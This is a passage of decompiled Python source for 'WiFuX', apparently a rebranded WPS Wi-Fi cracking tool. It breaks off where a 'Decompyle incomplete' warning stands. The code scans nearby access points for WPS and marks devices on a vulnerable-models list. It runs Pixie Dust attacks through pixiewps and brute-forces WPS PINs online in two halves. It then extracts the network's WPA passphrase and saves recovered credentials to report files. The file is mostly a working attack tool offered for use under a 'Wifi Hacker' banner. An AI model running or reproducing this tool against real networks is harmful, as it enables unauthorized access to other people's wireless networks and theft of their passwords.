        pixiecmd = 'pixiewps --pke {} --pkr {} --e-hash1 {} --e-hash2 {} --authkey {} --e-nonce {}'.format(self.pke, self.pkr, self.e_hash1, self.e_hash2, self.authkey, self.e_nonce)
        if full_range:
            pixiecmd += ' --force'
        return pixiecmd


class ConnectionStatus:
    def __init__(self):
        self.status = ''
        self.last_m_message = 0
        self.essid = ''
        self.wpa_psk = ''

    def isFirstHalfValid(self):
        return self.last_m_message > 5

    def clear(self):
        self.__init__()


class BruteforceStatus:
    def __init__(self):
        self.start_time = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        self.mask = ''
        self.last_attempt_time = time.time()
        self.attempts_times = collections.deque(maxlen=15)
        self.counter = 0
        self.statistics_period = 5

    def display_status(self):
        average_pin_time = statistics.mean(self.attempts_times)
        if len(self.mask) == 4:
            percentage = int(self.mask) / 11000 * 100
        else:
            percentage = (0.9090909090909091 + int(self.mask[4:]) / 11000) * 100
        print('[*] {:.2f}% complete @ {} ({:.2f} seconds/pin)'.format(percentage, self.start_time, average_pin_time))

    def registerAttempt(self, mask):
        self.mask = mask
        self.counter += 1
        current_time = time.time()
        self.attempts_times.append(current_time - self.last_attempt_time)
        self.last_attempt_time = current_time
        if self.counter == self.statistics_period:
            self.counter = 0
            self.display_status()

    def clear(self):
        self.__init__()


class Companion:
    '''Main application part'''

    def __init__(self, interface, save_result=False, print_debug=False):
        self.interface = interface
        self.save_result = save_result
        self.print_debug = print_debug
        self.tempdir = tempfile.mkdtemp()
        with tempfile.NamedTemporaryFile(mode='w', suffix='.conf', delete=False) as temp:
            temp.write('ctrl_interface={}\nctrl_interface_group=root\nupdate_config=1\n'.format(self.tempdir))
            self.tempconf = temp.name
        self.wpas_ctrl_path = f'{self.tempdir}/{interface}'
        self.__init_wpa_supplicant()
        self.res_socket_file = f'{tempfile._get_default_tempdir()}/{next(tempfile._get_candidate_names())}'
        self.retsock = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM)
        self.retsock.bind(self.res_socket_file)
        self.pixie_creds = PixiewpsData()
        self.connection_status = ConnectionStatus()
        user_home = str(pathlib.Path.home())
        self.sessions_dir = f'{user_home}/.BiRi/sessions/'
        self.pixiewps_dir = f'{user_home}/.BiRi/pixiewps/'
        self.reports_dir = os.path.dirname(os.path.realpath(__file__)) + '/reports/'
        if not os.path.exists(self.sessions_dir):
            os.makedirs(self.sessions_dir)
        if not os.path.exists(self.pixiewps_dir):
            os.makedirs(self.pixiewps_dir)
        self.generator = WPSpin()

    def __init_wpa_supplicant(self):
        print('[*] Running wpa_supplicant…')
        cmd = 'wpa_supplicant -K -d -Dnl80211,wext,hostapd,wired -i{} -c{}'.format(self.interface, self.tempconf)
        self.wpas = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, encoding='utf-8', errors='replace')
        while not os.path.exists(self.wpas_ctrl_path):
            pass

    def sendOnly(self, command):
        '''Sends command to wpa_supplicant'''

        self.retsock.sendto(command.encode(), self.wpas_ctrl_path)

    def sendAndReceive(self, command):
        '''Sends command to wpa_supplicant and returns the reply'''

        self.retsock.sendto(command.encode(), self.wpas_ctrl_path)
        b, address = self.retsock.recvfrom(4096)
        inmsg = b.decode('utf-8', errors='replace')
        return inmsg

    def __handle_wpas(self, pixiemode=False, verbose=None):
        if not verbose:
            verbose = self.print_debug
        line = self.wpas.stdout.readline()
        if not line:
            self.wpas.wait()
            return False
        line = line.rstrip('\n')
        if verbose:
            sys.stderr.write(line + '\n')
        if line.startswith('WPS: '):
            if 'Building Message M' in line:
                n = int(line.split('Building Message M')[1].replace('D', ''))
                self.connection_status.last_m_message = n
                print('[*] Sending WPS Message M{}…'.format(n))
                return True
            if 'Received M' in line:
                n = int(line.split('Received M')[1])
                self.connection_status.last_m_message = n
                print('[*] Received WPS Message M{}'.format(n))
                if n == 5:
                    print('[+] The first half of the PIN is valid')
                return True
            if 'Received WSC_NACK' in line:
                self.connection_status.status = 'WSC_NACK'
                record_nack(getattr(self, '_current_bssid', None))
                print('[*] Received WSC NACK')
                print('[-] Error: wrong PIN code')
                return True
            if 'Enrollee Nonce' in line and 'hexdump' in line:
                self.pixie_creds.e_nonce = get_hex(line)
                assert len(self.pixie_creds.e_nonce) == 32
                if pixiemode:
                    print('[P] E-Nonce: {}'.format(self.pixie_creds.e_nonce))
                return True
            if 'DH own Public Key' in line and 'hexdump' in line:
                self.pixie_creds.pkr = get_hex(line)
                assert len(self.pixie_creds.pkr) == 384
                if pixiemode:
                    print('[P] PKR: {}'.format(self.pixie_creds.pkr))
                return True
            if 'DH peer Public Key' in line and 'hexdump' in line:
                self.pixie_creds.pke = get_hex(line)
                assert len(self.pixie_creds.pke) == 384
                if pixiemode:
                    print('[P] PKE: {}'.format(self.pixie_creds.pke))
                return True
            if 'AuthKey' in line and 'hexdump' in line:
                self.pixie_creds.authkey = get_hex(line)
                assert len(self.pixie_creds.authkey) == 64
                if pixiemode:
                    print('[P] AuthKey: {}'.format(self.pixie_creds.authkey))
                return True
            if 'E-Hash1' in line and 'hexdump' in line:
                self.pixie_creds.e_hash1 = get_hex(line)
                assert len(self.pixie_creds.e_hash1) == 64
                if pixiemode:
                    print('[P] E-Hash1: {}'.format(self.pixie_creds.e_hash1))
                return True
            if 'E-Hash2' in line and 'hexdump' in line:
                self.pixie_creds.e_hash2 = get_hex(line)
                assert len(self.pixie_creds.e_hash2) == 64
                if pixiemode:
                    print('[P] E-Hash2: {}'.format(self.pixie_creds.e_hash2))
                return True
            if 'Network Key' in line and 'hexdump' in line:
                self.connection_status.status = 'GOT_PSK'
                self.connection_status.wpa_psk = bytes.fromhex(get_hex(line)).decode('utf-8', errors='replace')
            return True
        if ': State: ' in line:
            if '-> SCANNING' in line:
                self.connection_status.status = 'scanning'
                print('[*] Scanning…')
            return True
        if 'WPS-FAIL' in line and self.connection_status.status != '':
            self.connection_status.status = 'WPS_FAIL'
            print('[-] wpa_supplicant returned WPS-FAIL')
            return True
        if 'Trying to authenticate with' in line:
            self.connection_status.status = 'authenticating'
            if 'SSID' in line:
                self.connection_status.essid = codecs.decode("'".join(line.split("'")[1:-1]), 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
            print('[*] Authenticating…')
            return True
        if 'Authentication response' in line:
            print('[+] Authenticated')
            return True
        if 'Trying to associate with' in line:
            self.connection_status.status = 'associating'
            if 'SSID' in line:
                self.connection_status.essid = codecs.decode("'".join(line.split("'")[1:-1]), 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
            print('[*] Associating with AP…')
            return True
        if 'Associated with' in line and self.interface in line:
            bssid = line.split()[-1].upper()
            if self.connection_status.essid:
                print('[+] Associated with {} (ESSID: {})'.format(bssid, self.connection_status.essid))
                return True
            print('[+] Associated with {}'.format(bssid))
            return True
        if 'EAPOL: txStart' in line:
            self.connection_status.status = 'eapol_start'
            print('[*] Sending EAPOL Start…')
            return True
        if 'EAP entering state IDENTITY' in line:
            print('[*] Received Identity Request')
            return True
        if 'using real identity' in line:
            print('[*] Sending Identity Response…')
        return True

    def __runPixiewps(self, showcmd=False, full_range=False):
        print('[*] Running Pixiewps…')
        cmd = self.pixie_creds.get_pixie_cmd(full_range)
        if showcmd:
            print(cmd)
        r = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE, stderr=sys.stdout, encoding='utf-8', errors='replace')
        print(r.stdout)
        if r.returncode == 0:
            lines = r.stdout.splitlines()
            for line in lines:
                if '[+]' not in line:
                    continue
                if 'WPS pin' in line:
                    pin = line.split(':')[-1].strip()
                    if pin == '<empty>':
                        pin = "''"
                    return pin
        return False

    def __credentialPrint(self, wps_pin=None, wpa_psk=None, essid=None):
        print(f"[+] WPS PIN: '{wps_pin}'")
        print(f"[+] WPA PSK: '{wpa_psk}'")
        print(f"[+] AP SSID: '{essid}'")

    def __saveResult(self, bssid, essid, wps_pin, wpa_psk):
        if not os.path.exists(self.reports_dir):
            os.makedirs(self.reports_dir)
        filename = self.reports_dir + 'stored'
        dateStr = datetime.now().strftime('%d.%m.%Y %H:%M')
        with open(filename + '.txt', 'a', encoding='utf-8') as file:
            file.write('{}\nBSSID: {}\nESSID: {}\nWPS PIN: {}\nWPA PSK: {}\n\n'.format(dateStr, bssid, essid, wps_pin, wpa_psk))
        writeTableHeader = not os.path.isfile(filename + '.csv')
        with open(filename + '.csv', 'a', newline='', encoding='utf-8') as file:
            csvWriter = csv.writer(file, delimiter=';', quoting=csv.QUOTE_ALL)
            if writeTableHeader:
                csvWriter.writerow(['Date', 'BSSID', 'ESSID', 'WPS PIN', 'WPA PSK'])
            csvWriter.writerow([dateStr, bssid, essid, wps_pin, wpa_psk])
        print(f'[i] Credentials saved to {filename}.txt, {filename}.csv')

    def __savePin(self, bssid, pin):
        filename = self.pixiewps_dir + '{}.run'.format(bssid.replace(':', '').upper())
        with open(filename, 'w') as file:
            file.write(pin)
        print('[i] PIN saved in {}'.format(filename))

    def __prompt_wpspin(self, bssid):
        pins = self.generator.getSuggested(bssid)
        if len(pins) > 1:
            print(f'PINs generated for {bssid}:')
            print('{:<3} {:<10} {:<}'.format('#', 'PIN', 'Name'))
            for i, pin in enumerate(pins):
                number = '{})'.format(i + 1)
                line = '{:<3} {:<10} {:<}'.format(number, pin['pin'], pin['name'])
                print(line)
            pinNo = input('Select the PIN: ')
            try:
                if int(pinNo) in range(1, len(pins) + 1):
                    pin = pins[int(pinNo) - 1]['pin']
                else:
                    raise IndexError
            except Exception:
                print('Invalid number')
            return pin
        if len(pins) == 1:
            pin = pins[0]
            print('[i] The only probable PIN is selected:', pin['name'])
            pin = pin['pin']
            return pin

    def __wps_connection(self, bssid, pin, pixiemode=False, verbose=None):
        self._current_bssid = bssid
        if not verbose:
            verbose = self.print_debug
        self.pixie_creds.clear()
        self.connection_status.clear()
        self.wpas.stdout.read(300)
        print(f"[*] Trying PIN '{pin}'…")
        r = self.sendAndReceive(f'WPS_REG {bssid} {pin}')
        if 'OK' not in r:
            self.connection_status.status = 'WPS_FAIL'
            if r == 'UNKNOWN COMMAND':
                print('[!] It looks like your wpa_supplicant is compiled without WPS protocol support. Please build wpa_supplicant with WPS support ("CONFIG_WPS=y")')
                return False
            print('[!] Something went wrong — check out debug log')
            return False
        while True:
            res = self.__handle_wpas(pixiemode=pixiemode, verbose=verbose)
            if not res:
                break
            if self.connection_status.status == 'WSC_NACK':
                break
            if self.connection_status.status == 'GOT_PSK':
                break
            if self.connection_status.status == 'WPS_FAIL':
                break
        self.sendOnly('WPS_CANCEL')
        return False

    def single_connection(self, bssid, pin=None, pixiemode=False, showpixiecmd=False, pixieforce=False, store_pin_on_fail=False):
        if not pin:
            if pixiemode:
                try:
                    filename = self.pixiewps_dir + '{}.run'.format(bssid.replace(':', '').upper())
                    with open(filename, 'r') as file:
                        t_pin = file.readline().strip()
                        if input('[?] Use previously calculated PIN {}? [n/Y] '.format(t_pin)).lower() != 'n':
                            pin = t_pin
                        else:
                            raise FileNotFoundError
                except FileNotFoundError:
                    pin = self.generator.getLikely(bssid) or '12345670'
            else:
                pin = self.__prompt_wpspin(bssid) or '12345670'
        if store_pin_on_fail:
            try:
                self.__wps_connection(bssid, pin, pixiemode)
            except (KeyboardInterrupt, EOFError):
                print('\nAborting…')
                self.__savePin(bssid, pin)
                return False
        else:
            self.__wps_connection(bssid, pin, pixiemode)
        if self.connection_status.status == 'GOT_PSK':
            clear_lockout(bssid)
            self.__credentialPrint(pin, self.connection_status.wpa_psk, self.connection_status.essid)
            if self.save_result:
                self.__saveResult(bssid, self.connection_status.essid, pin, self.connection_status.wpa_psk)
            filename = self.pixiewps_dir + '{}.run'.format(bssid.replace(':', '').upper())
            try:
                os.remove(filename)
            except FileNotFoundError:
                pass
            return True
        if pixiemode:
            if self.pixie_creds.got_all():
                pin = self.__runPixiewps(showpixiecmd, pixieforce)
                if pin:
                    return self.single_connection(bssid, pin, pixiemode=False, store_pin_on_fail=True)
                return False
            print('[!] Not enough data to run Pixie Dust attack')
            return False
        if store_pin_on_fail:
            self.__savePin(bssid, pin)
        return False

    def __first_half_bruteforce(self, bssid, f_half, delay=None):
        '''
        @f_half — 4-character string
        '''

        checksum = self.generator.checksum
        while int(f_half) < 10000:
            t = int(f_half + '000')
            pin = '{}000{}'.format(f_half, checksum(t))
            self.single_connection(bssid, pin)
            if self.connection_status.isFirstHalfValid():
                print('[+] First half found')
                return f_half
            if self.connection_status.status == 'WPS_FAIL':
                print('[!] WPS transaction failed, re-trying last pin')
                return self.__first_half_bruteforce(bssid, f_half)
            f_half = str(int(f_half) + 1).zfill(4)
            self.bruteforce.registerAttempt(f_half)
            if delay:
                time.sleep(delay)
        print('[-] First half not found')
        return False

    def __second_half_bruteforce(self, bssid, f_half, s_half, delay=None):
        '''
        @f_half — 4-character string
        @s_half — 3-character string
        '''

        checksum = self.generator.checksum
        while int(s_half) < 1000:
            t = int(f_half + s_half)
            pin = '{}{}{}'.format(f_half, s_half, checksum(t))
            self.single_connection(bssid, pin)
            if self.connection_status.last_m_message > 6:
                return pin
            if self.connection_status.status == 'WPS_FAIL':
                print('[!] WPS transaction failed, re-trying last pin')
                return self.__second_half_bruteforce(bssid, f_half, s_half)
            s_half = str(int(s_half) + 1).zfill(3)
            self.bruteforce.registerAttempt(f_half + s_half)
            if delay:
                time.sleep(delay)
        return False

    def smart_bruteforce(self, bssid, start_pin=None, delay=None):
        if not start_pin or len(start_pin) < 4:
            try:
                filename = self.sessions_dir + '{}.run'.format(bssid.replace(':', '').upper())
                with open(filename, 'r') as file:
                    if input('[?] Restore previous session for {}? [n/Y] '.format(bssid)).lower() != 'n':
                        mask = file.readline().strip()
                    else:
                        raise FileNotFoundError
            except FileNotFoundError:
                mask = '0000'
        else:
            mask = start_pin[:7]
        try:
            self.bruteforce = BruteforceStatus()
            self.bruteforce.mask = mask
            if len(mask) == 4:
                f_half = self.__first_half_bruteforce(bssid, mask, delay)
                if f_half and self.connection_status.status != 'GOT_PSK':
                    self.__second_half_bruteforce(bssid, f_half, '001', delay)
                raise KeyboardInterrupt
            if len(mask) == 7:
                f_half = mask[:4]
                s_half = mask[4:]
                self.__second_half_bruteforce(bssid, f_half, s_half, delay)
            raise KeyboardInterrupt
        except (KeyboardInterrupt, EOFError):
            print('\nAborting…\nStay With\nTHBD')
            filename = self.sessions_dir + '{}.run'.format(bssid.replace(':', '').upper())
            with open(filename, 'w') as file:
                file.write(self.bruteforce.mask)
            if not None:
                pass
            print('[i] Session saved in {}'.format(filename))
            if args.loop:
                raise KeyboardInterrupt
            return
        print('[i] Session saved in {}'.format(filename))
        if args.loop:
            raise KeyboardInterrupt

    def cleanup(self):
        self.retsock.close()
        self.wpas.terminate()
        os.remove(self.res_socket_file)
        shutil.rmtree(self.tempdir, ignore_errors=True)
        os.remove(self.tempconf)

    def __del__(self):
        self.cleanup()


class WiFiScanner:
    '''docstring for WiFiScanner'''

    def __init__(self, interface, vuln_list=None):
        self.interface = interface
        self.vuln_list = vuln_list
        reports_fname = os.path.dirname(os.path.realpath(__file__)) + '/reports/stored.csv'
        try:
            with open(reports_fname, 'r', newline='', encoding='utf-8', errors='replace') as file:
                csvReader = csv.reader(file, delimiter=';', quoting=csv.QUOTE_ALL)
                next(csvReader)
                self.stored = []
                for row in csvReader:
                    self.stored.append((row[1], row[2]))
        except FileNotFoundError:
            self.stored = []

    def iw_scanner(self) -> Dict[int, dict]:
        '''Parsing iw scan results'''

        def handle_network(line, result, networks):
            networks.append({'Security type': 'Unknown', 'WPS': False, 'WPS locked': False, 'Model': '', 'Model number': '', 'Device name': ''})
            networks[-1]['BSSID'] = result.group(1).upper()

        def handle_essid(line, result, networks):
            d = result.group(1)
            networks[-1]['ESSID'] = codecs.decode(d, 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')

        def handle_level(line, result, networks):
            networks[-1]['Level'] = int(float(result.group(1)))

        def handle_securityType(line, result, networks):
            sec = networks[-1]['Security type']
            if result.group(1) == 'capability':
                if 'Privacy' in result.group(2):
                    sec = 'WEP'
                else:
                    sec = 'Open'
            elif sec == 'WEP':
                if result.group(1) == 'RSN':
                    sec = 'WPA2'
                elif result.group(1) == 'WPA':
                    sec = 'WPA'
            elif sec == 'WPA':
                if result.group(1) == 'RSN':
                    sec = 'WPA/WPA2'
            elif sec == 'WPA2' and result.group(1) == 'WPA':
                sec = 'WPA/WPA2'
            networks[-1]['Security type'] = sec

        def handle_wps(line, result, networks):
            networks[-1]['WPS'] = result.group(1)

        def handle_wpsLocked(line, result, networks):
            flag = int(result.group(1), 16)
            if flag:
                networks[-1]['WPS locked'] = True

        def handle_model(line, result, networks):
            d = result.group(1)
            networks[-1]['Model'] = codecs.decode(d, 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')

        def handle_modelNumber(line, result, networks):
            d = result.group(1)
            networks[-1]['Model number'] = codecs.decode(d, 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')

        def handle_deviceName(line, result, networks):
            d = result.group(1)
            networks[-1]['Device name'] = codecs.decode(d, 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')

        cmd = 'iw dev {} scan'.format(self.interface)
        proc = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, encoding='utf-8', errors='replace')
        lines = proc.stdout.splitlines()
        networks = []
        matchers = {re.compile('BSS (\\S+)( )?\\(on \\w+\\)'): handle_network, re.compile('SSID: (.*)'): handle_essid, re.compile('signal: ([+-]?([0-9]*[.])?[0-9]+) dBm'): handle_level, re.compile('(capability): (.+)'): handle_securityType, re.compile('(RSN):\\t [*] Version: (\\d+)'): handle_securityType, re.compile('(WPA):\\t [*] Version: (\\d+)'): handle_securityType, re.compile('WPS:\\t [*] Version: (([0-9]*[.])?[0-9]+)'): handle_wps, re.compile(' [*] AP setup locked: (0x[0-9]+)'): handle_wpsLocked, re.compile(' [*] Model: (.*)'): handle_model, re.compile(' [*] Model Number: (.*)'): handle_modelNumber, re.compile(' [*] Device name: (.*)'): handle_deviceName}
        for line in lines:
            if line.startswith('command failed:'):
                print('[!] Error:', line)
                return False
            line = line.strip('\t')
            for regexp, handler in matchers.items():
                res = re.match(regexp, line)
                if res:
                    handler(line, res, networks)
        networks = list(filter((lambda x: bool(x['WPS'])), networks))
        if not networks:
            return False
        networks.sort(key=(lambda x: x['Level']), reverse=True)
        network_list = {i + 1: network for i, network in enumerate(networks)}
        def truncateStr(s, length, postfix='…'):
            '''
            Truncate string with the specified length
            @s — input string
            @length — length of output string
            '''

            if len(s) > length:
                k = length - len(postfix)
                s = s[:k] + postfix
            return s

        def colored(text, color=None):
            '''Returns colored text'''

            if color:
                if color == 'green':
                    text = '\x1b[92m{}\x1b[00m'.format(text)
                    return text
                if color == 'red':
                    text = '\x1b[91m{}\x1b[00m'.format(text)
                    return text
                if color == 'yellow':
                    text = '\x1b[93m{}\x1b[00m'.format(text)
                    return text
                return text
            return text

        if self.vuln_list:
            print(tr('Tanda jaringan:', 'Network marks:') + '  {1} {0} {2} {0} {3}'.format('|', colored(tr('Mungkin Rentan', 'Possibly vulnerable'), color='green'), colored(tr('WPS terkunci', 'WPS locked'), color='red'), colored(tr('Sudah tersimpan', 'Already stored'), color='yellow')))
        print(tr('Daftar jaringan:', 'Networks list:'))
        print('{:<4} {:<18} {:<25} {:<8} {:<4} {:<27} {:<}'.format('#', 'BSSID', 'ESSID', 'Sec.', 'PWR', 'WSC device name', 'WSC model'))
        network_list_items = list(network_list.items())
        if args.reverse_scan:
            network_list_items = network_list_items[::-1]
        for n, network in network_list_items:
            number = f'{n})'
            model = '{} {}'.format(network['Model'], network['Model number'])
            essid = truncateStr(network['ESSID'], 25)
            deviceName = truncateStr(network['Device name'], 27)
            line = '{:<4} {:<18} {:<25} {:<8} {:<4} {:<27} {:<}'.format(number, network['BSSID'], essid, network['Security type'], network['Level'], deviceName, model)
            if (network['BSSID'], network['ESSID']) in self.stored:
                print(colored(line, color='yellow'))
            elif network['WPS locked']:
                print(colored(line, color='red'))
            elif self.vuln_list and model in self.vuln_list:
                print(colored(line, color='green'))
            else:
                print(line)
        return network_list

    def prompt_network(self) -> str:
        os.system('clear')
        print('\n\x1b[1;32m\n██╗    ██╗██╗███████╗██╗   ██╗██╗  ██╗\n██║    ██║██║██╔════╝██║   ██║╚██╗██╔╝\n██║ █╗ ██║██║█████╗  ██║   ██║ ╚███╔╝ \n██║███╗██║██║██╔══╝  ██║   ██║ ██╔██╗ \n╚███╔███╔╝██║██║     ╚██████╔╝██╔╝ ██╗\n ╚══╝╚══╝ ╚═╝╚═╝      ╚═════╝ ╚═╝  ╚═╝ \n\x1b[1;37m\n[\x1b[1;32m+\x1b[1;37m] Modified By: GsmXteaM (CrackMe)\n[\x1b[1;32m+\x1b[1;37m] GitHub     : GsmXteaM77\n[\x1b[1;32m+\x1b[1;37m] Facebook   : Ojo.Dumeh.Gan\n[\x1b[1;32m+\x1b[1;37m] Website    : https://github.com/GsmXteaM77 \n\x1b[1;32m\n\t\t\tVersion: WiFuX v3.4\n\x1b━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n')
        networks = self.iw_scanner()
        if not networks:
            print('[\x1b[1;31mi\x1b[1;37m] No WPS networks found!')
            print('[\x1b[1;33mi\x1b[1;37m] Turn on yout hotspot if turned off!')
            print('[\x1b[1;33mi\x1b[1;37m] Turn on wifi for some moment then turn off!')
            print('[\x1b[1;33mi\x1b[1;37m] Turn off location if turned on!')
            for i in range(4, -1, -1):
                sys.stdout.write('\r[\x1b[1;33m+\x1b[1;37m] Restarting in [\x1b[1;33m' + str(i + 1) + '\x1b[1;37m] second!')
                time.sleep(1)
                sys.stdout.flush()
            return self.prompt_network()
        try:
            print('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━')
            networkNo = input('[\x1b[1;33m?\x1b[1;37m] Select target (press Enter to refresh): ')
            if networkNo.lower() in ('r', '0', ''):
                return self.prompt_network()
            if int(networkNo) in networks.keys():
                return networks[int(networkNo)]['BSSID']
            raise IndexError
        except Exception:
            print('[\x1b[1;31m!\x1b[1;37m] Invalid number')


def ifaceUp(iface, down=False):
    if down:
        action = 'down'
    else:
        action = 'up'
    cmd = 'ip link set {} {}'.format(iface, action)
    res = subprocess.run(cmd, shell=True, stdout=sys.stdout, stderr=sys.stdout)
    if res.returncode == 0:
        return True
    return False

def die(msg):
    sys.stderr.write(msg + '\n')
    sys.exit(1)

def usage():
    return _localize("\nWiFuX-Wifi Hacker By GSMXTEAM (modified).\n\n%(prog)s <arguments>\n\nRequired arguments:\n    -i, --interface=<wlan0>  : Name of the interface to use\n\nOptional arguments:\n    -b, --bssid=<mac>        : BSSID of the target AP\n    -p, --pin=<wps pin>      : Use the specified pin (arbitrary string or 4/8 digit pin)\n    -K, --pixie-dust         : Run Pixie Dust attack\n    -B, --bruteforce         : Run online bruteforce attack\n\nAdvanced arguments:\n    -d, --delay=<n>          : Set the delay between pin attempts [0]\n    -w, --write              : Write AP credentials to the file on success\n    -F, --pixie-force        : Run Pixiewps with --force option (bruteforce full range)\n    -X, --show-pixie-cmd     : Always print Pixiewps command\n    --vuln-list=<filename>   : Use custom file with vulnerable devices list ['vulnwsc.txt']\n    --iface-down             : Down network interface when the work is finished\n    -l, --loop               : Run in a loop\n    -r, --reverse-scan       : Reverse order of networks in the list of networks. Useful on small displays\n    -v, --verbose            : Verbose output\n\nExample:\n    %(prog)s -i wlan0 -b 00:90:4C:C1:AC:21 -K\n")

if __name__ == '__main__':
    import argparse
    _pre = sys.argv[1:]
    for _i, _a in enumerate(_pre):
        if _a == '--lang' and _i + 1 < len(_pre) and _pre[_i + 1] in ('id', 'en'):
            set_lang(_pre[_i + 1])
        elif _a.startswith('--lang=') and _a.split('=', 1)[1] in ('id', 'en'):
            set_lang(_a.split('=', 1)[1])
    parser = argparse.ArgumentParser(description=tr('WiFuX - Alat Audit WPS oleh GSMXTEAM (engine lama).', 'WiFuX-Wifi Hacker By GSMXTEAM (modified).'), epilog=tr('Contoh: %(prog)s -i wlan0 -b 00:90:4C:C1:AC:21 -K', 'Example: %(prog)s -i wlan0 -b 00:90:4C:C1:AC:21 -K'))
    parser.add_argument('--lang', type=str, choices=['id', 'en'], default=None, help='Bahasa / Language: id atau en')
    parser.add_argument('-i', '--interface', type=_valid_iface, required=True, help=tr('Nama interface yang dipakai', 'Name of the interface to use'))
    parser.add_argument('-b', '--bssid', type=_valid_bssid, help=tr('BSSID AP target', 'BSSID of the target AP'))
    parser.add_argument('-p', '--pin', type=str, help=tr('Pakai PIN tertentu (string bebas atau PIN 4/8 digit)', 'Use the specified pin (arbitrary string or 4/8 digit pin)'))
    parser.add_argument('-K', '--pixie-dust', action='store_true', help=tr('Jalankan serangan Pixie Dust', 'Run Pixie Dust attack'))
    parser.add_argument('-F', '--pixie-force', action='store_true', help=tr('Jalankan Pixiewps dengan --force (bruteforce rentang penuh)', 'Run Pixiewps with --force option (bruteforce full range)'))
    parser.add_argument('-X', '--show-pixie-cmd', action='store_true', help=tr('Selalu tampilkan perintah Pixiewps', 'Always print Pixiewps command'))
    parser.add_argument('-B', '--bruteforce', action='store_true', help=tr('Jalankan serangan bruteforce online', 'Run online bruteforce attack'))
    parser.add_argument('-d', '--delay', type=float, help=tr('Atur jeda antar percobaan PIN', 'Set the delay between pin attempts'))
    parser.add_argument('-w', '--write', action='store_true', help=tr('Tulis kredensial ke file saat berhasil', 'Write credentials to the file on success'))
    parser.add_argument('--iface-down', action='store_true', help=tr('Matikan interface jaringan setelah selesai', 'Down network interface when the work is finished'))
    parser.add_argument('--vuln-list', type=str, default=os.path.dirname(os.path.realpath(__file__)) + '/vulnwsc.txt', help=tr('Pakai file daftar perangkat rentan sendiri', 'Use custom file with vulnerable devices list'))
    parser.add_argument('-l', '--loop', action='store_true', help=tr('Jalankan berulang (loop)', 'Run in a loop'))
    parser.add_argument('-r', '--reverse-scan', action='store_true', help=tr('Balik urutan jaringan di daftar. Berguna di layar kecil', 'Reverse order of networks in the list of networks. Useful on small displays'))
    parser.add_argument('-v', '--verbose', action='store_true', help=tr('Output detail (verbose)', 'Verbose output'))
    args = parser.parse_args()
    if not _require_license():
        sys.exit(0)
    if sys.hexversion < 3170544:
        die('The program requires Python 3.6 and above')
    if os.getuid() != 0:
        die('Run it as root')
    if not ifaceUp(args.interface):
        die('Unable to up interface "{}"'.format(args.interface))
    while True:
        try:
            if not args.bssid:
                pass
            try:
                with open(args.vuln_list, 'r', encoding='utf-8') as file:
                    vuln_list = file.read().splitlines()
            except FileNotFoundError:
                vuln_list = []
            else:
                scanner = WiFiScanner(args.interface, vuln_list)
                if not args.loop:
                    print('[*] BSSID not specified (--bssid) — scanning for available networks')
                args.bssid = scanner.prompt_network()
                if args.bssid:
                    companion = Companion(args.interface, args.write, print_debug=args.verbose)
                    if args.bruteforce:
                        companion.smart_bruteforce(args.bssid, args.pin, args.delay)
                    else:
                        companion.single_connection(args.bssid, args.pin, args.pixie_dust, args.show_pixie_cmd, args.pixie_force)
                if not args.loop:
                    pass
        except (KeyboardInterrupt, EOFError):
            if args.loop:
                if input('\n[?] Exit the script (otherwise continue to AP scan)? [N/y] ').lower() == 'y':
                    print(tr('Dibatalkan. Stay With GSMXTEAM!', 'Aborted. Stay With GSMXTEAM!'))
            break
        try:
            args.bssid = None
        except (KeyboardInterrupt, EOFError):
            if args.loop:
                if input('\n[?] Exit the script (otherwise continue to AP scan)? [N/y] ').lower() == 'y':
                    print(tr('Dibatalkan. Stay With GSMXTEAM!', 'Aborted. Stay With GSMXTEAM!'))
            break
    if args.iface_down:
        ifaceUp(args.interface, down=True)
# WARNING: Decompyle incomplete
